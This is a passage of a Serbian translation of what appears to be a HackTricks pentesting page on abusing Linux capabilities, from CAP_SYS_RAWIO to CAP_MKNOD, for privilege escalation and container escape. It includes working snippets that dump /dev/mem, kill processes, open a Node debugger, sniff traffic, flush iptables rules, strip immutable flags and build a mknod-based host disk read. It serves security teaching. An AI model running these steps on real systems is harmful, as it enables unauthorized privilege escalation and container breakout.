[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) omogućava brojne osetljive operacije, uključujući pristup datotekama `/dev/mem`, `/dev/kmem` ili `/proc/kcore`, izmenu vrednosti `mmap_min_addr`, pristup sistemskim pozivima `ioperm(2)` i `iopl(2)`, kao i raznim diskovnim komandama. `FIBMAP ioctl(2)` је такође омогућен овом могућношћу, што је и раније изазивало проблеме у [прошлости](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Према страници приручника, она носиоцу такође омогућава да обавља низ операција специфичних за уређај на другим уређајима.<sup>[[14]](#references)</sup>

Ово може бити корисно за **ескалацију привилегија** и **излазак из Docker контејнера**.<sup>[[14]](#references)</sup>

Сама могућност не излаже користан интерфејс. За излазак из контејнера потребни су и доступан уређај или ресурс на хосту, дозволе уређајне cgroup групе и система датотека, као и техника специфична за хардвер и језгро. Строге поставке за `/dev/mem`, закључавање језгра, виртуелизација, seccomp и LSM смернице обично уклањају генеричке начине приступа. Најпре проверите ову могућност и њену изложеност:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Ако је `/dev/mem` одобрени интерфејс, у изолованом лабораторијском окружењу може се демонстрирати откривање меморије чвора преко границе читањем и хеширањем опсега изабраног на основу мапе хардвера тог окружења:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Немојте нагађати опсег: читање неких MMIO области може имати споредне ефекте, а адреса која је исправна на једној платформи може управљати хардвером или меморијом језгра на другој. Измена меморије језгра или управљање уређајем захтевају одобрен доказ специфичан за платформу; не постоји безбедан универзални пример директног уписа.

## CAP_KILL

**Ова могућност заобилази провере дозвола за слање сигнала процесима у случајевима које дефинише језгро**.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Претпоставимо да бинарна датотека **`python`** има ову могућност. Ако бисте могли да **измените и неку конфигурацију сервиса или сокета** (или било коју конфигурациону датотеку повезану са сервисом), могли бисте да је компромитујете, а затим да прекинете процес повезан са тим сервисом и сачекате да се нова конфигурациона датотека изврши са вашим злонамерним изменама.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Ескалација привилегија помоћу kill**

Ако имате могућност слања сигнала kill и покренут је **node програм као root** (или као други корисник), вероватно бисте могли да му **пошаљете** **сигнал SIGUSR1** и натерате га да **отвори Node отклањач грешака** на који можете да се повежете.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Ова могућност дозвољава повезивање на интернет портове испод 1024.** Она не даје непосредно шире могућности за ескалацију привилегија.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Ако **`python`** има ову могућност, моћи ће да слуша на било ком порту, па чак и да се са њега повеже на било који други порт (неки сервиси захтевају повезивање са портова за које су потребне посебне привилегије).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) омогућава процесима да **креирају RAW и PACKET сокете**, што им омогућава да генеришу и шаљу произвољне мрежне пакете. То може довести до безбедносних ризика у окружењима са контејнерима, као што су лажирање пакета, убацивање саобраћаја и заобилажење контрола мрежног приступа. Злонамерни актери могли би то да искористе за ометање рутирања контејнера или угрожавање безбедности мреже хоста, нарочито без одговарајуће заштите заштитним зидом. Поред тога, **CAP_NET_RAW** омогућава операције као што је ping помоћу RAW ICMP захтева.<sup>[[14]](#references)</sup>

**Ово може омогућити хватање пакета одговарајућим интерфејсом сокета.** Не даје непосредно шире могућности за ескалацију привилегија.<sup>[[14]](#references)</sup>

За пут до откривања акредитива, проверите и да ли тренутни налог може да покрене алатку за хватање саобраћаја са ефективним могућностима, да ли релевантни саобраћај пролази преко интерфејса видљивог у његовом мрежном простору имена и да ли се подаци за потврду идентитета шаљу у отвореном тексту. На пример, HTTP Basic акредитиви преко нешифрованог HTTP-а могу се уочити на повратној петљи ако алатка за хватање саобраћаја има приступ том интерфејсу. Прелазак на други налог захтева и да ухваћени акредитив функционише за други идентитет; могућност на датотеци или видљив захтев за пријаву сами по себи не доказују поновну употребу лозинке.

На бежичном хосту, извршни алат за WPS проверу као што је `reaver` са ефикасном дозволом `CAP_NET_RAW`, као и приступна тачка и интерфејс у режиму монитора видљиви кроз `iw dev`, представљају додатни траг за проверу. То **није** доказ да је могуће искористити ескалацију привилегија: приступна тачка мора да омогући WPS PIN аутентификацију без ефикасног закључавања, да буде доступна преко бежичног интерфејса и да открије PSK; привилегије на хосту мењају се само ако се тај PSK поново користи за налог. Пасивно набрајање треба да прикаже режиме и могућности интерфејса, а не да шаље пробне пакете или испробава PIN кодове. Погледајте [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) за слабост WPS PIN-а и [документацију пројекта Reaver](https://github.com/shift/reaver-wps) за понашање алата.

**Пример са бинарном датотеком**

Ако бинарна датотека **`tcpdump`** има ову могућност, моћи ћете да је користите за пресретање мрежних информација.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Ако **окружење** додели ову могућност, **`tcpdump`** може да је користи и за њушкање мрежног саобраћаја.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком 2**

Следећи пример је код у **`python2`** који може бити користан за пресретање саобраћаја на интерфејсу „**lo**“ (**локални хост**). Код је преузет из лабораторијске вежбе „_Основе: CAP-NET_BIND + NET_RAW_“ са [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) даје носиоцу могућност да **мења конфигурацију мреже**, укључујући поставке заштитног зида, табеле рутирања, дозволе сокета и поставке мрежног интерфејса у тренутном мрежном простору имена. Може да омогући и промискуитетни режим на интерфејсу у том простору имена; то може открити саобраћај достављен том интерфејсу, али само по себи не омогућава њушкање произвољних интерфејса у другим мрежним просторима имена.<sup>[[14]](#references)</sup>

Ове операције утичу на **тренутни мрежни простор имена** процеса. Контрола стања мреже хоста захтева `--network=host`, Kubernetes поставку `hostNetwork: true` или засебан механизам за улазак у простор имена. Сам `CAP_NET_RAW` није универзални приступ љусци хоста, али је учествовао у документованом, протоколски специфичном начину бекства: историјски ланац напада на GCE комбиновао је root, мрежни простор имена хоста, `CAP_NET_ADMIN`, `CAP_NET_RAW`, нешифровани метаподаци саобраћаја и захтев гостујућег агента подложан трци који је убацио SSH кључ. Погледајте [GCP - бекство из Docker мреже](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) за све предуслове и напомене о савременим HTTPS метаподацима.

**Пример са бинарном датотеком**

Претпоставимо да бинарна датотека **python** има ове могућности.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Ова могућност дозвољава измену ознака инода, као што су ознаке „непроменљиво“ и „само за додавање“.** Она не даје непосредно шира овлашћења за ескалацију привилегија.<sup>[[14]](#references)</sup>

**Пример са бинарном датотеком**

Ако откријете да је датотека непроменљива, а python има ову могућност, можете **уклонити атрибут непроменљивости и омогућити измену датотеке:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Операције `FS_IOC_GETFLAGS` и `FS_IOC_SETFLAGS` читају и ажурирају ознаке инода; `FS_IMMUTABLE_FL` је ознака непроменљивости која се уклања у овом примеру.<sup>[[27]](#references)</sup>

> [!TIP]
> Имајте на уму да се овај атрибут непроменљивости обично поставља и уклања помоћу:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) омогућава извршавање системског позива `chroot(2)`, који може омогућити излазак из слабо конфигурисаног `chroot(2)` затвора применом познатих техника.<sup>[[11]](#references)[[14]](#references)</sup>

Ово је **могућност изласка из chroot затвора, а не самосталан излазак из контејнера на хост**. Она нити открива систем датотека хоста нити заобилази његове дозволе. Ако је коренски систем датотека хоста већ монтиран или доступан преко `/proc/<pid>/root`, `chroot()` само поставља то постојеће стабло као корен путања процеса. За промену простора имена монтирања помоћу `setns(2)` потребни су и `CAP_SYS_CHROOT` и `CAP_SYS_ADMIN` у корисничком простору имена позиваоца, као и `CAP_SYS_ADMIN` у корисничком простору имена који поседује циљни простор имена монтирања.<sup>[[14]](#references)</sup>

- [Како изаћи из различитих chroot решења](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: алат за излазак из chroot-а](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) омогућава извршавање системског позива `reboot(2)` за поновно покретање система, укључујући команде као што је `LINUX_REBOOT_CMD_RESTART2`; такође омогућава `kexec_load(2)` и, од Linux-а 3.17, `kexec_file_load(2)` за учитавање нових, односно потписаних кернела за случај пада система.<sup>[[14]](#references)</sup>

Унутар приватног PID простора имена, подржан захтев за `reboot()` гаси init процес тог простора имена уместо да поново покрене хост. Зато је за утицај на поновно покретање хоста неопходан почетни PID простор имена, обично путем дељења PID простора са хостом. Преузимање контроле помоћу kexec-а додатно захтева компатибилну слику, доступан системски позив и попустљиву политику закључавања и потписивања. Не покрећите ниједну од ових операција на дељеном хосту само ради провере могућности:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) је у Linux-у 2.6.37 издвојен из ширег **CAP_SYS_ADMIN** , чиме је изричито омогућена употреба позива `syslog(2)`. Ова могућност омогућава преглед адреса језгра преко `/proc` и сличних интерфејса када је поставка `kptr_restrict` подешена на 1; она контролише излагање адреса језгра. Од Linux-а 2.6.39, подразумевана вредност за `kptr_restrict` је 0, што значи да су адресе језгра изложене, мада многе дистрибуције из безбедносних разлога постављају вредност на 1 (скривају адресе од свих осим uid 0) или 2 (увек скривају адресе).<sup>[[14]](#references)</sup>

Поред тога, **CAP_SYSLOG** омогућава приступ излазу команде `dmesg` када је `dmesg_restrict` постављен на 1. Упркос овим изменама, **CAP_SYS_ADMIN** и даље омогућава обављање операција `syslog`, због историјских разлога.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) проширује функционалност системског позива `mknod` изван креирања обичних датотека, FIFO-ова (именованих цеви) или UNIX доменских сокета. Конкретно, омогућава креирање специјалних датотека, међу којима су:<sup>[[14]](#references)</sup>

- **S_IFCHR**: специјалне знаковне датотеке, односно уређаји као што су терминали.
- **S_IFBLK**: специјалне блоковске датотеке, односно уређаји као што су дискови.

Ова могућност је корисна процесима којима је потребно да креирају датотеке уређаја, укључујући знаковне и блоковске уређаје.<sup>[[14]](#references)</sup>

Укључена је у документовани подразумевани скуп могућности Docker-а; проверите стварну конфигурацију окружења за извршавање уместо да претпоставите да свака имплементација користи исте подразумеване вредности ([подразумевана листа могућности у Moby-ју](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

За излазак из контејнера, `CAP_MKNOD` може да направи недостајућу референцу на стварни уређај хоста, али **не** креира сам уређај и **не** заобилази cgroup уређаја. Потпун ланац захтева:

1. Ефективан `CAP_MKNOD` у почетном корисничком простору имена, јер креирање уређаја није ограничено простором имена.
2. Исправан тип блоковског или знаковног уређаја и главни/споредни бројеви за стварни хост уређај.
3. Дозвола уређајне cgroup групе за приступ том уређају.
4. Компатибилан читач који подржава систем датотека или `CAP_SYS_ADMIN` за монтирање блоковског система датотека.
5. Дозвола система датотека и LSM-а за креирање и коришћење чвора.

За лабораторијски блоковски уређај породице ext чији су стварни главни/споредни бројеви `252:1`, провера само за читање изгледа овако:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Замените бројеве онима које пријави `/sys/class/block/<device>/dev`. Ако креирање чвора успе, али отварање врати `Operation not permitted`, уређајна cgroup група и даље блокира приступ. То је уобичајен исход у контејнеру који има само подразумевани Docker-ов `CAP_MKNOD`, без изричитог одобрења приступа уређају.

Постоји и засебна техника **локалног повећања привилегија која захтева два упоришта** , коју не треба мешати са директним приступом уређају из контејнера. Рут процес у контејнеру који дели почетни кориснички простор може да креира чвор блоковског уређаја, док непривилегована љуска на хосту са истим UID-ом отвара тај чвор преко `/proc/<container-pid>/root`. Отварање се затим проверава у cgroup групи хостове љуске, па забрана приступа уређајној cgroup групе контејнера више не штити уређај.<sup>[[7]](#references)</sup>

Унутар контејнера креирајте чвор и оставите да ради процес са UID-ом постојећег упоришта на хосту:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Из постојеће хостове љуске са тим UID-ом пронађите PID хоста за успавани процес контејнера и употребите његов procfs корен као путању до уређаја:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

За овај ланац потребна су оба упоришта, кориснички простор са пресликавањем идентитета или дељени кориснички простор, дозвола за пролаз кроз циљни `/proc/<pid>/root`, стварни уређај са исправним главним/споредним бројевима и спољна cgroup група која дозвољава отварање. `hidepid`, правила приступа ptrace-у, LSM, некомпатибилност система датотека или поновно пресликавање корисничког простора могу да прекину овај ланац. Историјска техника је вредна управо зато што објашњава како `/proc/<pid>/root` може да заобиђе ограничење уређајне cgroup групе *контејнера* ; она не тврди да `CAP_MKNOD` сам по себи омогућава излаз из уобичајено изолованог контејнера.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

На актуелним језгрима Linux-а која подржавају могућности датотека, **`CAP_SETPCAP`** омогућава нити да дода могућности из свог скупа ограничења у свој наследни скуп, да избаци могућности из свог скупа ограничења и да мења своје безбедносне битове. Не омогућава процесу да произвољно додељује могућности другом процесу; то понашање постоји само у језгрима старијим од 2.6.25 која не подржавају могућности датотека.<sup>[[14]](#references)</sup>

Системски позив `capset()` може да измени сопствене ефективни, дозвољени и наследни скуп нити, али нови дозвољени скуп не може да садржи могућности изван постојећег дозвољеног скупа, а измене наследног скупа и даље подлежу ограничењима језгра.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [AttackDefense (Pentester Academy) - лабораторијске вежбе за повећање привилегија помоћу Linux могућности](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Повећање привилегија у Linux-у](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Основе Linux контејнера: могућности](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux могућности: увод](https://linux-audit.com/linux-capabilities-101/)
- [5] [Коришћење Linux могућности](https://www.linuxjournal.com/article/5737)
- [6] [Прекомерне могућности](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Злоупотреба приступа просторима имена за монтирање преко /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Могућности у Линуксу: зашто постоје и како функционишу](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Разумевање могућности у Линуксу](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC за заобилажење seccomp-а ако је ptrace дозвољен](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Како изаћи из различитих решења chroot-а](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c — оригинални експлоит за излазак из Docker-а помоћу CAP_DAC_READ_SEARCH, аутора Себастијана Крамера](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) — страница приручника за Линукс](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) — страница приручника за Линукс](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) — страница приручника за Линукс](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) — страница приручника за Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) — страница приручника за Линукс](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Покретање контејнера — документација за Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) — страница приручника за Линукс](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) — страница приручника за Линукс](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) — страница приручника за Линукс](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) — страница приручника за Линукс](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) — страница приручника за Линукс](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) — страница приручника за Линукс](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
